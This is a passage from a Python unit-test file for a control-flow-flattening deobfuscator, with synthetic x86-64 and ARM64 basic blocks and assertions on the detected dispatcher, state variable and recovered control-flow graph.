            BasicBlock(
                address=0x401300,
                size=14,
                instructions=[
                    "0x401300: mov ebx, 0",
                    "0x401305: mov eax, 0x44556677",
                    "0x40130a: jmp 0x4010f0",
                ],
                jump_target=0x4010F0,
            ),
            # Shared latch: stores eax to [rbp - 0x4] and jumps to dispatcher
            BasicBlock(
                address=0x4010F0,
                size=8,
                instructions=[
                    "0x4010f0: mov dword ptr [rbp - 0x4], eax",
                    "0x4010f3: jmp 0x401020",
                ],
                jump_target=0x401020,
            ),
            # Epilogue (default target)
            BasicBlock(
                address=0x401400,
                size=6,
                instructions=[
                    "0x401400: mov eax, ebx",
                    "0x401402: pop rbp",
                    "0x401403: ret",
                ],
            ),
        ],
    )

    res = deobfuscate_cfg(cfg)
    assert res.flattening_detected is True
    assert res.dispatcher is not None
    assert res.dispatcher.dispatcher_addr == 0x401020
    assert res.dispatcher.state_var == "[rbp-0x4]"
    assert res.dispatcher.state_map == {
        "0x11223344": 0x401100,
        "0x22334455": 0x401200,
        "0x33445566": 0x401300,
    }

    bmap = {b.address: b for b in res.deobfuscated_cfg.blocks}
    assert set(bmap.keys()) == {0x401000, 0x401100, 0x401200, 0x401300, 0x401400}
    assert bmap[0x401000].jump_target == 0x401100
    assert bmap[0x401100].jump_target == 0x401200
    assert bmap[0x401100].fail_target == 0x401300
    assert bmap[0x401200].jump_target == 0x401400
    assert bmap[0x401300].jump_target == 0x401400


def test_direct_in_degree_2_arm64_compare_chain_varying_temps() -> None:
    """Dispatcher with strictly in_degree == 2 (no latch) and 3 compare blocks reading [sp, #0xc] into w1/w17/w2."""
    cfg = CfgResult(
        backend="capstone",
        address=0x5000,
        name="direct_indeg2_arm64",
        blocks=[
            BasicBlock(
                address=0x5000,
                size=28,
                instructions=[
                    "0x5000: mov w9, #0x3344",
                    "0x5004: movk w9, #0x1122, lsl #16",
                    "0x5008: mov w10, #0x6677",
                    "0x500c: movk w10, #0x4455, lsl #16",
                    "0x5010: mov w11, #0x99aa",
                    "0x5014: movk w11, #0x7788, lsl #16",
                    "0x5018: str w9, [sp, #0xc]",
                    "0x501c: b #0x5020",
                ],
                jump_target=0x5020,
            ),
            # Dispatcher has strictly 2 predecessors: entry (0x5000) and Worker A (0x5100)
            BasicBlock(
                address=0x5020,
                size=12,
                instructions=[
                    "0x5020: ldr w1, [sp, #0xc]",
                    "0x5024: cmp w1, w9",
                    "0x5028: b.eq #0x5100",
                ],
                jump_target=0x5100,
                fail_target=0x5030,
            ),
            BasicBlock(
                address=0x5030,
                size=12,
                instructions=[
                    "0x5030: ldr w17, [sp, #0xc]",
                    "0x5034: cmp w17, w10",
                    "0x5038: b.eq #0x5200",
                ],
                jump_target=0x5200,
                fail_target=0x5040,
            ),
            BasicBlock(
                address=0x5040,
                size=12,
                instructions=[
                    "0x5040: ldr w2, [sp, #0xc]",
                    "0x5044: cmp w2, w11",
                    "0x5048: b.eq #0x5300",
                ],
                jump_target=0x5300,
                fail_target=0x5400,
            ),
            # Worker A updates [sp, #0xc] conditionally to w10 or w11 and returns to dispatcher
            BasicBlock(
                address=0x5100,
                size=16,
                instructions=[
                    "0x5100: cmp w0, #1",
                    "0x5104: csel w8, w10, w11, eq",
                    "0x5108: str w8, [sp, #0xc]",
                    "0x510c: b #0x5020",
                ],
                jump_target=0x5020,
            ),
            BasicBlock(
                address=0x5200,
                size=8,
                instructions=["0x5200: mov w0, #42", "0x5204: ret"],
            ),
            BasicBlock(
                address=0x5300,
                size=8,
                instructions=["0x5300: mov w0, #0", "0x5304: ret"],
            ),
            BasicBlock(
                address=0x5400,
                size=8,
                instructions=["0x5400: mov w0, #-1", "0x5404: ret"],
            ),
        ],
    )

    res = deobfuscate_cfg(cfg)
    assert res.flattening_detected is True
    assert res.dispatcher is not None
    assert res.dispatcher.dispatcher_addr == 0x5020
    assert res.dispatcher.in_degree == 2
    assert res.dispatcher.state_var == "[sp+0xc]"

    bmap = {b.address: b for b in res.deobfuscated_cfg.blocks}
    assert set(bmap.keys()) == {0x5000, 0x5100, 0x5200, 0x5300}
    assert bmap[0x5000].jump_target == 0x5100
    assert bmap[0x5100].jump_target == 0x5200
    assert bmap[0x5100].fail_target == 0x5300
